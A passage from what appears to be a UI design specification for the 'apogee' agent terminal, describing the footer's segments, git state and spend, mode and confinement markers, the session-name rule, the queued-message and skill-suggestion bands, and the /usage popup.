A background `sub_agent` (ADR 0094) is such a workflow of one item. Its call paints as a
background-workflow call, the way a background `fan_out`'s does, and never as a delegation block:
the delegation's name sits over the call's immediate answer, and the row has no run to open and
never joins a `✦ Sub-agents (N)` group. Its finish line names it as a sub_agent over the
delegation's name — `background sub_agent <name> finished — items 1 · ok 1 · …` (or `stopped`),
and `background sub_agent <name> failed — <reason>` for a run that could not proceed — where a
`fan_out`'s or a recipe's reads `background workflow <name> …`. In `/workflows` its row ends on
`· sub_agent` after the id, and its detail's hint offers no `^s save as recipe`. Pressing `^s` there
gives a note saying why, and `⏎` on its one stage's row opens that stage's one item.

**And the three facts an *idle* frame may still carry.** Idle otherwise says nothing for itself — the
input box below already invites a message — but the slot is where a surface that has gone leaves its
fact, and two of them are owed at idle; the third is a wait in flight. The first is the `/settings` pane's `settings — esc close`
(above), for a window that could seat none of it. The second belongs to the **session** rather than
to a pane: a run that started with **no server bound** — nothing recorded to start on, a `server:`
naming an entry that is gone, or nothing configured at all (ADR 0036) — carries its state here for
as long as that holds. With entries to choose between it reads `no server bound — /server to
choose`, and with none it reads `no servers configured — add one to ~/.apogee/config.yaml and
restart`: the state, and the one act that ends it. Such a run opens by ASKING — the `/server` picker
under a notice saying why it came up unasked, or `/settings` when there is nothing to pick and the
read-only `servers` row is the pointer — and the fact is what survives the `esc` that closes that
pane, so a frame the human dismissed the question on never looks like an ordinary idle session. The
pane's fact wins where both are owed, being the more urgent of the two: a modal is swallowing every
keypress but the frame chords on a window showing none of it, and the session's fact is still there when it closes. The
fact goes the moment a server is bound. The third is the **busy indicator** — `<glyph> <phrase> ·
<clock>` while the session waits on a launcher verb, a git action, a record load, a naming call, a
first beat or an MCP server's dial (the status line's spinner, above). It ranks below both, and the slot holds one at a
time: a wait is narrated only once neither of the other two is owed.

---

## The footer's upstream slot

**What it carries.** The footer's content row states the upstream on the left — `host ✦ model ✦
effort ✦ workdir`, the sketch's `workstation ✦ qwen3.6-27B-Q4_K_S.gguf ✦ high ✦ ~/Repos/apogee` —
and the autonomy mode on the right. The host is the bound `servers:` entry's own name — the name IS
a server's alias (ADR 0036 decision 1) — falling back to the endpoint's own host for the unlisted
`--endpoint` start that has no name, and any segment nothing has named is dropped with its
separator. The model is the row's one accent: it wears its own `footer-accent` role (`#c8c8f0`), a
step out of the muted facts around it — between `muted-bright` and `user-text` in brightness — and
tested in every shipped scheme to stay apart from the four `mode-*` tones, from `error`, from the git
tones and from `muted`. A custom scheme that names no `footer-accent` inherits `dark`'s, silently,
as it does any role it omits. The model segment is a control as well, the footer's third click target
beside the mode marker and the git segment: a click anywhere on it — on every cell the fit leaves it,
a truncated model's `…` included — opens what bare `/model` opens, the launcher's profiles where a
launcher is wired, else the models the server advertises, or notes what `/model` would note instead.
It answers on the footer's click gates (below, "The footer's click gates"): while apogee is busy —
a Turn running, a git action, a `/bg` launch — or a decision is pending, the click opens nothing and
notes `switching model waits until apogee is idle`, and with a profile load in flight it names that
load. The host segment is the fourth click target: a click anywhere on it opens what bare
`/server` opens, the switch server picker, and it is a target exactly where `/server` would open
that picker — a host that can switch servers and at least one configured `servers:` entry, the one
this session is on included. Where `/server` would only note that there is nothing to switch to —
the unlisted `--endpoint` start, a config with no `servers:` block — the host is no target: a
click there names nothing and the pointer stays an arrow. Like `/server` the switch is idle-only,
so on the same gates as the model segment a busy click opens nothing and notes `switching server
waits until apogee is idle`. Two segments that are not about the upstream can follow the workdir:
the workspace's git state and the session's spend (both below).

**While you watch.** A read-only watch keeps naming your own host, model and effort, the binding
of the session you parked and that `esc` returns you to. The workdir and the git state become the
watched session's, and the workdir is led by a `watching` marker of its own, so neither is ever
read as apogee's own workspace — `workstation ✦ qwen3.6-27B-Q4_K_S.gguf ✦ high ✦ watching ✦
~/Repos/other ✦ feature 2Δ 0↓ 0↑`. The marker and the path both wear `footer-accent`: they state
the watch rather than a fact, so a `workdir` override in `ui.footer.colors` recolours neither. The
marker is no segment a layout names; it sits just before the workdir in whichever row names
`workdir` (a layout without it shows no marker), at the host's priority 1 below the workdir's 2,
so a narrowing row elides the path, then drops it, and still says `watching`. A watch whose
session names no workspace shows the marker alone, with no git segment. No footer control's click
opens anything while you watch (below, "The footer's click gates"). Leaving the watch
puts your own folder and branch back, unmarked. Beyond the footer, the status line's context gauge
is the watched run's too (see "The status line's right slot"), and the staged band shows none of
your own queued rows while you watch: they stay parked with your session and come back with it on
`esc`.

**The spend.** Once any call of the session has been priced (a `servers:` entry with a `price:`,
ADR 0093), the run gains one more segment at its end, after the workdir and the git state: the
session's **Spend (money)** in the configured `currency:` label — `workstation ✦
qwen3.6-27B-Q4_K_S.gguf ✦ high ✦ ~/Repos/apogee ✦ 0.42 USD`. It is the WHOLE session's amount — the main agent's, every sub-agent's and every
Workflow's, background ones included — the same sum the `/usage` pane's `session` row states, so
the two never name different amounts. Where some of those calls ran on a server with no `price:`,
the amount is the floor it is and reads `≥ 0.42 USD`. A session that priced no call shows no
segment at all, never a `0.00`: an unpriced call is not a free one. It sits last because it is a
running tally rather than a fact about where the session points, and it is priority 5 — the FIRST
thing a narrow row gives up, before the git state and the effort word, since the `/usage` pane
states it in full.

**The git state.** In a git workspace the run gains one segment between the workdir and the spend:
the branch and three counts, `<branch> NΔ N↓ N↑` — `workstation ✦ qwen3.6-27B-Q4_K_S.gguf ✦ high ✦
~/Repos/apogee ✦ main 5Δ 0↓ 4↑ ✦ 0.42 USD`. `Δ` counts the changed paths, each once (a staged,
edited, renamed, conflicted or untracked path alike); `↓` is how many commits the branch is behind
its upstream and `↑` how many it is ahead. The marks keep their shape under `ui.glyphs: safe`. The
segment states only what git compared: `↓` and `↑` are absent on a branch with no upstream (or one
whose upstream is gone), since a `0↓ 0↑` there would claim a level the branch was never measured
against; a detached HEAD has no branch to name, so the counts stand alone (`5Δ`); and outside a
work tree the segment is absent with its separator. A repository the git tools refuse — one whose
own config names a command to run — is not read as no repository: the segment reads `git refused`
in the `error` tone, at the same priority, and the first read that finds a refusal (or a different
one) posts one routine note — the refusal sentence, naming the key, then `Move the key to your
global git config if you trust it.` — while a refusal that stands is noted only once. A refusal of
a watched session's workspace shows the marker and posts no note. The branch is the repository's text, so its escape
sequences are stripped before it is measured or painted. The branch and every zero count sit in
the footer's own muted tone; a non-zero count takes the tone of what it means — a non-zero `Δ` (work
not yet committed) and `↓` (upstream commits not yet merged) in `warning` (`#d7af5f`), a non-zero
`↑` (commits ready to push) in `success` (`#43d389`) — so a tree with something to say lifts out of
the row in the colour of what it says while a clean one stays quiet. Both roles are tested to stay
apart from every `mode-*` tone and from `error` in every shipped scheme, and under a colourless
terminal profile the segment reads exactly as it does in colour. git never runs on the render path: a poll reads the
state off the frame every 5 s after the last read landed (stretched when a read was slow, and
backed off to a minute where the read failed or found no work tree), and a Turn's end asks for one
more read at once, so what the model just changed is counted when it stops. While you watch a live
session the same poll reads the watched session's workspace instead (none at all where the watch
names no workspace), and leaving the watch reads yours again at once. A failed read keeps
the counts the footer had rather than blanking them. So that `↓` sees commits pushed since you last
fetched, apogee also runs `git fetch` in the background every 5 minutes while the branch has an
upstream — never prompting, never in a refused repository, and never while you watch a live
session — behind
[`ui.git-fetch`](docs/manual/configuration.md#the-terminal-ui--ui), on by default; off, the counts
are what the repository already knows. It is priority 4: a narrow row gives it up after the spend
and before the effort word, because it is a fact about the working tree that `git status` restates
rather than one about where the session points.

**And the git state is a control too** (ADR 0108). The whole segment — the branch and its counts,
on every cell the fit leaves it — is a click target, the footer's second beside the mode marker,
and `/git` is its keyboard reach. A click opens the git actions picker (below, "And the same
overlay offers the git actions"): fetch, pull, push, sync, switch branch and rebase onto upstream,
each the user's own act — outside the Approver and the mode, like `/undo`, and through the same
hardened runner the reads use, so a refused repository stays refused and gets no action: a click on
its `git refused` marker, like `/git` there, notes the refusal sentence instead of opening the
picker (and `/git` with no repository at all notes `no git here — …`). An action notes
`git <verb>…` as it starts and its result as it lands — `git pull: fast-forwarded 1 commit`, or
`git <verb> failed — ` and git's own message — and asks for a read at once, so the counts show
what it did. The segment answers on the footer's click gates (below, "The footer's click gates"): a Turn running
or a decision pending is answered with the note `git actions wait for the Turn to end`, because the
picker opens only at idle. While an action runs, a submitted prompt and a second action wait for it
(`git push is still running — git actions wait for it to finish`) and a quit holds its exit until it
lands; it is bounded only by a generous backstop, never by a deadline a slow box would miss.
Repository hooks never run on these acts — the hardened runner empties them — so a hook you rely
on, a git-lfs `pre-push` among them, needs that git run in a shell.

**The effort word.** The thinking-effort segment sits with the upstream facts and before the
workdir, because how hard the model is asked to think is a property of the model answering, not of
where the session is pointed. It states the level the NEXT request will actually carry, resolved
session override ▸ profile `thinking.effort:` ▸ the level the server reported as its own default ▸
the word `auto` when a supported dial has no default anyone can name (ADR 0060). It is present
exactly when `/effort` is: a model whose server advertises no dial contributes no word, and the
segment leaves with its separator like any other the run does not name. While the engine holds
reasoning off after a stall (`reasoning-off-after-stall`) the word is `off`, whatever the layers say,
except on a model whose server reports its reasoning as mandatory, which keeps its level.

**The mode marker's symbol.** The mode is stated as a glyph and its word, one rung per shape:
`⊞ plan`, `◐ ask before`, `✔ allow edits`, `⏵⏵ auto`. The glyph is rendered in the SAME styled run
as the word, so it carries the mode's own colour by construction rather than by being coloured to
match — there is no separately toned badge here, and no way for the two halves to drift apart. The
symbol belongs to the marker alone: everywhere the mode is said in a sentence instead (the
confinement overlay's "the current mode is ask before") it is the word by itself, where a glyph
would only be noise. A mode off the ladder states its word with no glyph rather than borrowing
another rung's shape.

**And its confinement word.** On the `auto` rung — and only there — the marker carries a second
word after a `·`, for the blast radius that rung is actually running with: `confined` (fenced to
the workspace by a backend that can enforce it), `gated` (the backend cannot fence here, so every
terminal command falls back to approval), or `unconfined` (the user's own "I am the sandbox").
Confinement attaches to Auto alone (ADR 0012), so the three lower rungs carry no word: they gate
every subprocess call through Approval whatever the flag says, and a word there would name a fence
nothing reads. Each word has its own tone. `gated` rides inside the marker's own styled run, taking
the mode's colour with the glyph and the word; `confined` is split off into the `success` tone on
the same black field, the green that says the fence holds; `unconfined` is split off into the
`error` tone — the offline segment's treatment — because it is the one state where Auto runs with
the user's full privileges, and the footer says so in the colour that means it. A split word's `·`
travels with it, so the painted runs re-join to exactly the marker's text and the click target is
unchanged. The word is read live, so a `/confine off` moves it on the next frame.

**And it is a control.** The whole marker is a click target — the glyph, the word, and on `auto` the
blast-radius word with them, ONE rect acting on the MODE. A click opens the four-rung mode picker:
the same ladder `⇧⇥` walks, taking the rung it lands on through the same seam that chord does. It is
a picker and never a cycle, because a pointer that advances one rung per click hides the rungs it
skipped. The confinement word is along for the ride rather than a second control: it is a fact ABOUT
the mode, so a click on it says exactly what a click on the glyph says. When it answers is
stated once for all four controls (below, "The footer's click gates"); `⇧⇥` stays the every-state route. And in the one case below where the window is too narrow to seat the marker whole
— narrower than the ordinary narrow window, which now keeps it rather than the segments beside it —
nothing is drawn and a click on the footer names nothing.

**The footer's click gates.** The mode marker, the git segment, the model segment and the host
segment are rows of one table of controls (`internal/tui/footercontrols.go`), which the click and
the pointer shape both read, so when each answers is stated once, here. All four share one gate: none answers in the
errored state, nor while a modal surface owns input — a picker already open, the `/sessions`
browser, the `/workflows` view or the `/settings` pane — since a surface opened from under a higher
modal rung is one the human can neither answer nor close; there a click on the footer names nothing
and the pointer stays an arrow. The approval and ask prompts are not such a surface: they leave the
footer to each control's own answer. Past the shared gate the controls part. The **mode marker**
needs a live state — idle or a Turn running — because the picker it opens can hold the keyboard
only there: with a decision pending (an approval or an ask) a click on it opens nothing and the
pointer stays an arrow. The **git**, **model** and **host** segments answer in every state the
shared gate admits: a click drives `/git`, bare `/model` or bare `/server` through the path a typed
line takes, so it meets the command's own gates and says what the command would say, and while a
Turn runs or a decision is pending it opens nothing and notes `git actions wait for the Turn to
end`, `switching model waits until apogee is idle` or `switching server waits until apogee is
idle` — a click is never queued for the next idle the way a typed line is. The host segment alone
has a condition of its own: it is a control only where bare `/server` would open its picker (above,
"What it carries"), and elsewhere it is plain text. During a
watch every control opens nothing: a click raises the watch's `read-only — you are watching this
session; esc goes back` flash.

**What it is.** Frameless rows below the prompt box, which closes its own `╰─╯` frame — one row
per row `ui.footer.rows` names (one or two), top to bottom, each carrying the segments its row names
in the order it names them; unset, the key's default lays them out on two rows, the upstream
(host, model, effort and the mode marker) above the workspace (workdir, git and spend). The
footer used to be three rows of chrome — a `├──┤` divider standing in for the edge the box was
missing, the content between two `│` bars, and a `╰──╯` rule under it — and each row now takes the
**status line's** posture instead, below the box rather than above it: the two-column
`bodyIndent` lead, one unbroken black field to the window's full width, and on the row naming
`mode` the mode marker ending `bodyIndent` short of the edge — the same column the gauge ends in
(above) — with `✦ offline` just left of it; `offline` is no segment of its own and stands on that
row alone, and the marker's click answers on that row alone. A row that does not name `mode` fills
its black field to the same trailing margin. A narrow window does not
give up an end: each row is composed TO the width, on its own — what follows is one row's fit, and a
segment gives way only to the segments on its own row. Before it gives up anything it SHORTENS: the
workdir and the branch are the row's two long, free-form facts, and a shortened one still names
which one it is, so they middle-elide first. The workdir goes a step at a time, its head and its
tail kept a component shallower each step and the middle given to an `…` — `~/repos/apogee/internal/tui`,
then `~/repos/…/internal/tui`, then `~/…/tui` — down to its floor `…/tui` (a rooted path keeps its
root: `/home/…/tui`). Then the branch middle-elides a cell a column (`feature/lon…branch-name`),
its counts whole beside it and still in their tone, down to its floor of eight cells of its own
name (`feat…name`); a branch no longer than that floor and its `…` is never elided. Only past both floors does a segment
drop, and that rung states the workdir and the branch in full again — the drop is what bought the
room. The session's spend goes first (above, "The spend"), then the git state ("The git state"),
and then the row spends its columns in the order it is read for — the effort word, then the
workdir, then the host. What is left is what the row never gives up: the model, the
`✦ offline` marker and the mode marker, and those three only give way to each other — the model
truncates with an `…` before it goes at all, then `offline` goes. The marker drops
only where it cannot seat whole between its two margins, and only THERE does the row keep the older
shape, the left info truncated to the window: a clipped mode word would name a blast radius the
session is not in, so the marker is stated whole or not at all.

**And the hairline under it.** The footer is the last thing the frame *says*, but it is not the last
row: a `▁` hairline closes the screen beneath it — the `▔` at the top of the bottom chrome
**inverted** (upper one-eighth block against lower), in the same recessive dim tone, so the whole
bottom section is bracketed by one rule above the status line and its mirror below the footer. It is
what the footer's old `╰──╯` left behind, and it is deliberately a RULE rather than a border: it
belongs to the chrome as a whole, not to the one row above it, which is why it closes the screen
without re-boxing the footer. Without it the workdir line sat flush against the terminal's last row
with nothing under it, and read as cut off rather than as light.

**Where the window went.** The context window used to close that run, and it does not any more:
the status line's gauge states it, beside what the conversation has actually spent
(`8k/98k 8% ▉░░░░░░░░░`), which is the only place the number tells the reader something that changes.
The window is still a session fact — a change to it is still noted in the transcript — it simply
has one home in the chrome now. It keeps exactly one: the fill a collapsed sub-agent run states on
its summary line is a *different agent's* window said on that run's own block, which is transcript
content and not a second gauge — at the top level the chrome gains nothing from a delegate having
run. Inside that run's view the chrome's one gauge is the run's own ("Where it ends"), so the number
the reader sees is always the fill of the transcript on screen.

**The workdir the upstream facts end on.** The last of the upstream facts is the local directory
this session is rooted in — only the git state and the spend, which are about the tree and the
session rather than where the session points, come after it — written with the home directory as `~` (`~/Repos/apogee`). The substitution happens only at a
component boundary, so a sibling that merely opens with home's spelling stays whole — the same
boundary rule the tool cards' workspace shortening uses. It is resolved once, at start-up, and is
the one fact in the slot that no upstream state can change: it sits **after** the model precisely
so the line reads outward-in — the server, the model on it, and last the directory here.

**The words that stand in for a model.** The model is replaced whenever there is no binding to
report, and only ever by one word. It is the **model segment alone** that gives way: the host is
where the session is still trying to reach, and the workdir is a local fact, so both stay put
behind the stand-in word.

- `connecting…` while a wired heartbeat has not bound a model: the seconds between the first paint
  and the first landed beat, and again after a `/server` switch until the new server answers.
- `loading <profile>…` while a profile load is in flight. It **outranks** `connecting…`, and
  it replaces a model that is still bound, because the launcher is in the middle of invalidating
  that binding and the profile being waited on is the more specific truth. `/unload-model` and
  `/stop-server` show `unload-model…` and `stop-server…` the same way — neither has a profile to
  name, so the slot spells the verb the human typed back at them.

The slot holds one word at a time and says nothing else: an actuation's own progress steps are
transcript notes, not chrome. The `✦ offline` marker is separate again — it is *appended* to the
**end** of the left slot in the error tone once the offline crossing is made, after the workdir,
the git state, the spend and whatever the model segment is showing, so it closes the line rather than displacing a fact.
A server that answers but is still loading its model is not offline: the same slot and glyph read
`✦ loading` instead, in the warning tone, from the beat that finds the load until one finds the
server up — and before the first bind the model slot's `connecting…` stand-in steps aside, so
`loading` is the footer's one word for that state. Wherever this file says how the `✦ offline`
marker fits, `✦ loading` fits the same way.

---

## The top rule wears the session's name

**What it says.** The `▔` hairline that caps the bottom chrome carries the session's name, centered,
in place of the rule runes it would otherwise draw there — `▔▔▔▔ the name ▔▔▔▔`, as the sketch at the
top of this file shows it. The shape is `<▔ run><space><name><space><▔ run>`, the two spaces always
present so the name never touches a rule rune, and the three pieces together measure exactly the
window's width. It costs the frame no row: the rule already existed and already spanned the window,
so the name rides a row the transcript had already paid for and the row inventory above is unchanged.
**The only thing that clips the name is the room the rule leaves.** There is no fixed maximum: three
`▔` cells and one space stay on EACH side, always — that is what makes the row read as a rule
*carrying* a name rather than as a caption with two stubs — which fixes the name's room at `w - 8`. A
name is shown WHOLE whenever it fits, however long it is, and is truncated with an `…` only when it
would not, so a short name in a wide window keeps its long `▔` runs. It is the runs that flex, not
the name that shrinks to some arbitrary number. The truncation is in **cells**, like every other
width in this document and unlike a rune count, because this row is painted into the cell buffer: a
CJK name gives up half as many glyphs to fit the same room, and a rune-based clip would overrun the
window on exactly those names. The fill the label does not spend is split with the lead run taking
half rounded down, so on an odd fill the name sits one column left of dead centre — a reader who
counts columns would otherwise take that for a bug.

**Which name.** Two answers, in the order a session acquires them: the name the automatic naming call
or either form of `/rename` decided, and failing that the same first-prompt heuristic the first save
stamps, which names the rule from the human's opening request the instant it is sent — hours before a
naming call can answer. The gate on that second branch is "the transcript has a first user text", not
"the heuristic returned something": the heuristic answers a dated `Session <date>` for a session that
has said nothing, and a rule naming the calendar would be worse than a rule naming nothing. A session
that HAS spoken keeps whatever the heuristic makes of it, dated fallback included — that is the title
its record carries, and the rule agreeing with the `/sessions` browser is the point.

**What an unnamed session gets.** The plain unbroken rule, with no placeholder in the name's slot —
not `apogee`, not anything else. The rule is a rule that carries a name when there is one, and the
frame is already unmistakably this program's from every other row, so a stand-in would be noise on
the one row that has nothing to say yet. `/clear` therefore returns the row to a plain rule with the
session it starts.

**What it deliberately does not say.** No spinner, no clock, no working marker. The row states an
IDENTITY — which conversation this is, for a human scanning a screen full of panes — and a row that
changed every frame would be a gauge in the place the reader uses to tell one window from another.
Everything live already has a home in the chrome below it, one row down.

**How it degrades.** Below six cells a name is not a name, it is an ellipsis with a hint, so when
`w - 8` falls under six the row degrades to the plain unbroken rule rather than showing a stub. The
boundary is crisp: `w = 13` is a plain rule, `w = 14` carries a six-cell name between two three-cell
runs. A zero-width frame — reachable before the first size message lands — paints no row at all.

**The strip.** The name is untrusted twice over: it is a model's reply to the naming call, and it is a
stored record's title read back off disk, which nothing sanitizes on the way in. It goes through the
module's one strip in its one-line form, the same one the naming pipeline uses (whole escape
sequences AND every control character, the newline and the tab folded to a space) and then has its
whitespace runs collapsed, so a pasted multi-line name occupies one row
rather than smuggling a newline into the frame. Here a control character is a LAYOUT bug as much as a
security one: it breaks the row's measure, and every row of this frame is squared to the window.

---

## The staged-interjection band

**What it shows, and when.** A message typed while the agent is working is *staged*, not sent: it
waits its turn and goes out at the next safe seam. Every staged message waiting to go out shows as
one row in a band sitting directly above the input box — the slot closest to the box, below the
status line. A **command** that needs a quiet engine, typed or accepted from the menu while the
agent works, is *queued* the same way and shows in the same band (its row is described below). The
band exists only while something is queued, in whichever state holds it: a live queue draining as
the agent runs, or a queue held over at idle after a cancel. An empty queue paints nothing at all —
no rows, and no frame either.

**One group, framed.** The rows are one contiguous block, never interleaved with other chrome, and
the group is framed by one blank band row above and one below so it reads as its own object between
the status line and the box. The frame belongs to the band: it appears and disappears with it.

**Painted edge to edge.** Every row of the band — the content rows and the two blank framing rows
alike — is faint text on a black field spanning the **full window width**. A row is clipped
ANSI-aware to the window with a `…` tail and then padded back out to that same width, so the black
runs to both edges and the terminal's own background never shows through past the text. The input
box directly beneath has the same black interior, so band and box read as one joined block of
chrome — the status line's posture, one row up.

**A row.** `  ⧖ message`: two spaces of indent (`bodyIndent` — the same body column the status
line's text and the transcript's own body sit in, so the ⧖ lines up with the spinner column above),
the ⧖ staged-interjection marker, one space, then the message flattened to a single line (runs of
whitespace collapse to one space) as a preview. The message itself is untouched; this is only how a
waiting row is shown. A row addressed to a **sub-agent** leads with where it is going —
`  ⧖ queued for scout — check the tests` — for the reason the run view's own section gives above.

**A queued command's row.** `  ⧖ queued command: /clear` — the same indent, marker and faint field
as a message row, then the line it will run (`/verb`, with its arguments when the verb read any),
labelled as a command because a bare `/verb` would read like a skill token and this band is the one
place on screen that says the line is waiting to **run** rather than to be sent. The queued commands
paint **below** every staged message, oldest to newest among themselves, so a queued command is
always the row nearest the box — the one Backspace takes back first. They count in the band's row
budget, its cap and the status line's `N queued` readout exactly as message rows do; what they do
not share is the hold: a cancel or a fault holds messages only, and the queued commands run at that
very idle, so the `N queued messages held` note counts messages alone.

**Order and cap.** Rows are in delivery order, oldest first — so the row nearest the input box is
the newest, the one Backspace takes back. At most three content rows show at once
(`maxQueuedRows`); the strip steals its height from the transcript viewport, so an unbounded queue
would squeeze the conversation off the screen. Past the cap the **newest** rows are the ones kept
and a `  … N more queued` marker rides at the top of the group, inside the frame and indented and
painted like every other row, so the count says nothing was dropped. The worst case on screen is
six rows: the cap, the marker, and the two framing rows.

**The cap is the band's taste; the frame's row budget is the answer to it** (the section on height
above). The band is one of the surfaces sharing the rows above the input box, and it gives way
before any pane does, so a short window — or an open pane beside it — cuts it below three rows and
sometimes to none. What the budget drops is counted in **the same** `… N more queued` marker the
cap overflows into, one wording for one fact, and the marker outranks the rows it describes: a band
with one row to spend spends it on the count, not on one of five. Below three rows there is no
honest band left — its frame, one row and a marker do not fit — so it is not drawn at all, and the
status line's `N queued` readout is what carries the count, as it does in every frame the band
appears in.

**What the band is not.** Once a staged message is delivered it leaves the band and appears in the
transcript as its own ⧖ block, which keeps the transcript's own look. The status line's `N queued`
readout is separate too, and reads the same count from the same queue.

---

## The skill-suggestion band

**What it shows, and when.** While a message is being typed, the draft is ranked against the skill
catalog and the skills that clearly fit, up to three, are named in **one row** directly above the
input box — the same slot the staged strip sits in, one step nearer the box. It is advice about the draft and nothing else: no
part of the catalog reaches the model either way, and a skill becomes prompt text only when the human
invokes it with a `/token` (ADR 0061). The row appears as soon as the draft holds enough for the
matcher to answer honestly and disappears again the moment it does not — a draft of one or two words
gets no row rather than a guess.

**When it says nothing.** Five silences, each its own reason: the `ui.skill-suggestions` key is off
(the human asked for no band, and the Tab below is inert with it); no skill catalog is wired; a
dropdown is open — the `/` or `@` menu, or the suggestion menu Tab itself opens (the pane is already
answering the same question, and two answers to one question is noise); the matcher found too
little evidence in the draft; or the prompt is not the human's own to compose in — at an approval,
an ask or an error the row stands down whatever it last held, because it is advice about a draft
nobody is writing and it would name a key the decision surface has taken. It returns on the next
frame once the run is live again — the hints are never cleared, so no edit is required. A skill the draft already invokes is never suggested, and neither is
one that was on the row when a message went out — a plain send or a row staged while the agent works,
both being the human letting the line go, while a refusal or a `/command` line spends nothing. The
band therefore advises once per session per skill, and `/clear` and `/new` start that over.

**A row.** `  ✦ skills: /grill-me · /code-audit · /handoff   tab to pick`: two spaces of indent
(`bodyIndent`, the same body column every band row and the status line share), the ✦ skill glyph, the
word `skills:`, then at most **three** suggested skills as the `/id` tokens that invoke them,
separated by ` · `, and the legend `tab to pick` set off by three spaces. The ids are painted in the
prompt box's skill violet — the colour they will have once one is written into the box below — and
everything else in the band's faint text.

**Painted like the staged band.** Same field, same rules: full window width, clipped ANSI-aware with
a `…` tail and padded back out, so the black runs to both edges and joins the input box's own black
interior.

**One block with the staged band.** The two are siblings in one group, framed by **one** blank band
row above it. The hint row is the group's last row, directly above the box — the hint is about the
draft, the draft is in the box — and it takes the place of the staged band's **lower framing row**
rather than adding a row of its own, so the group still reads as one object instead of two framed
strips stacked on each other. With nothing staged the band is those two rows alone: the blank framing
row, and the hint under it.

**Give-way order: the hint goes first.** Of everything sharing the rows above the input box the hint
is the first thing dropped — before the staged rows, before any pane — because a staged message is a
fact the human put there and a suggestion is advice. The staged queue therefore takes its rows out of
the budget first and the hint is offered only what remains; beside a seated queue that price is zero
(it is taking a framing row that was already paid for), so a queue that is itself shedding rows loses
nothing by the hint being there. What the hint is never given is a budget the **queue** asked for and
did not get: a window too short to seat the staged rows is too short to spend on advice about the
draft instead, and nothing is drawn at all.

**Tab.** With the row showing and no dropdown open, Tab opens the merged `/` menu filtered to exactly
those skills, top match highlighted; the rows read exactly as they do in the typed `/` menu, and the
pane is titled `suggested skills`. Accepting one **inserts** its `/id ` token where the caret stands
— there was no typed partial to replace — leaving the rest of the draft untouched on both sides, and
⏎ therefore accepts rather than sending. Esc closes it and the next character typed closes it. While
it is up the band row itself stands down (see the silences above), since the pane repeats its rows
and owns the key the legend names. Tab never steals ⏎ from a message: the band is passive, and a
message sent with the row on screen is sent unchanged.

---

## The `/usage` popup

**What it answers, and why the gauge cannot.** `/usage` opens a bordered pane in the transcript-side
slot, listing what this session has **spent**: one row for the main agent, one for every sub-agent
that reported a count, and a session total. The status gauge is a *fill* — how full the window
stands right now — and a fill says nothing about the tokens a long run burned through and compacted
away, nor anything at all about a delegate whose window closed when its run ended. Both readings are
on the screen for the same session and they are different questions.

**Six columns, one row per agent — one more where a cache share was reported, one more where a
call was priced.** `agent · calls · prompt · completion · total · ctx`, under a header row painted a weight above the rows so the labels
are found without being read. A `cached` column joins them directly after `prompt` — the count it
qualifies, since it is a share of those very tokens rather than a spend beside them — and it is
drawn only when some agent on the pane reported one.
Servers that report no cache breakdown at all are still the majority, and a header over a column of
blanks would send the reader looking for a number nobody said; the verdict is taken once for the
whole pane, so an agent that reported no share leaves an empty cell under a column its neighbour
filled rather than shortening its row out of the columns beside it. A `cost` column joins after
`total` on the same rule, drawn only once some call was priced (a `servers:` entry with a `price:`,
ADR 0093): each row's **Spend (money)** in the configured `currency:` label, a `—` on a row whose
calls were all unpriced — counted, never priced at zero — and a `≥ ` before an amount that covers
only some of its calls, which is where the `session` row of a mixed session lands. `main` comes
first, then each delegate **in transcript order** — indented under it, named by the delegation's own
name or, unnamed, the first line of its task, clipped where it is longer than the column — and last
a `session` row, the agents above it added up. The counts are spelled in the coarse form the gauge
and a run's own reading already use (`21k`), a zero leaving its cell empty rather than printing a
`0` the column has to be scanned past; the `ctx` cell is the percentage the gauge labels its bar
with, clamped at 100 exactly as that one is. Two facts have no cell: a delegate that reported no
fill leaves `ctx` blank, because a fill without its limit is a number with no scale, and the
`session` row leaves it blank always, because two windows do not add up to a third.

**The total row appears only where there is something to total.** With no delegate the main row IS
the session, and a second row restating it would be noise. A **resumed** record whose stored delegate
spend outlived the blocks that earned it is the one case where the row stands with no delegate row
above it to point at: the tokens were spent by this session, and the runs that spent them are no
longer on the pane to be asked — a live run head's own reading replaces that stored figure the
moment one reports. A delegate that never reported a count is
not listed at all: a run whose child got no usage back is a fact about the server rather than a
spend, and a row of empty cells under the totals would read as one.

**Nothing counted yet is a sentence, not an empty table.** Before any completion has come back with
a token count — a fresh session, or a server that omits usage — the pane shows one line of prose
saying so, with no header row and no columns.

**The pointer dismisses it, and the wheel scrolls it.** A click **outside** the box dismisses
the report — and, because the pane is not modal, that click still lands where it was aimed: it seats
the caret in the prompt or starts a transcript selection exactly as it would have with no report up. A
click **inside** the box does nothing at all, and is swallowed rather than dragging a selection across
the transcript drawn under it. That is this pane's line of the frame-wide click rule — the pane under
the pointer owns the click, and what a click outside a box means is the one table under
*What "height" means* (above) — and it is the
lightest line of it: the report has no row to highlight and no answer to give, so it is the only pane
family where a click **on** a row does nothing either. The panes that ask a question take two clicks
on a row; this one takes none. The **wheel** scrolls the rows one notch at a time where a session fanned
out to more delegates than the pane was granted rows for — a window two rows smaller than the pane's
own, the report's rows keeping the house blank under the column header and the one over the hint
like every other pane's block, so a spend list scrolls two rows sooner than a count of its rows
alone would suggest — clamped at both ends — a scroll must not roll
past the last row and land back on the first — and the column header scrolls with them, being a row of
the list like any other. The report does not follow its tail as the other two panes do: a delegate row
appearing while it is open leaves the window where the reader put it, because this pane is a reading of
an accounting rather than a stream watched as it arrives.

**The keyboard scrolls the same rows.** `↑`/`↓` move the window a row and `PgUp`/`PgDn` a whole
window, through the same window and the same two ends the wheel stops at — the first row, and the
last FULL one — so a reader with no mouse is never left with a report they cannot see the bottom of,
and the two ways in cannot disagree about which rows are on the screen. The hint under the rows reads
`↑/↓ scroll · esc close`. While the report is up the page keys are ITS, not the transcript's: the
conversation behind the pane is the one list the human is not reading, and a `PgDn` that moved it
would scroll what is hidden.

**It is the lightest pane in the frame.** No filter, no selection, and no keys but `esc` and those
four: it is a question already answered rather than a decision surface, so the input box behind it
stays live and every other key — a printable one included — goes where it always went. Its verb is safe while the agent works — the pane reads
what the frame already holds and calls nothing — which is exactly when the question gets asked, so
it is one of the five reports — with `/inspect`, `/thinking`, `/advice` and `/mcp` — that can be up beside an
approval or ask prompt, seated below it, nearest the chrome. In the give-way order it sits between the `/settings` pane and the `/inspect` pane: it
yields to every surface the human is acting **in**, and the panes below it — the wire-traffic view,
and the dropdown the next keystroke re-derives among them — yield before it.

---

## The `/inspect` popup

**What it shows.** `/inspect` opens a bordered pane in the same transcript-side slot, listing what the
recent model calls actually put on the **wire**: the request body the engine marshalled and the
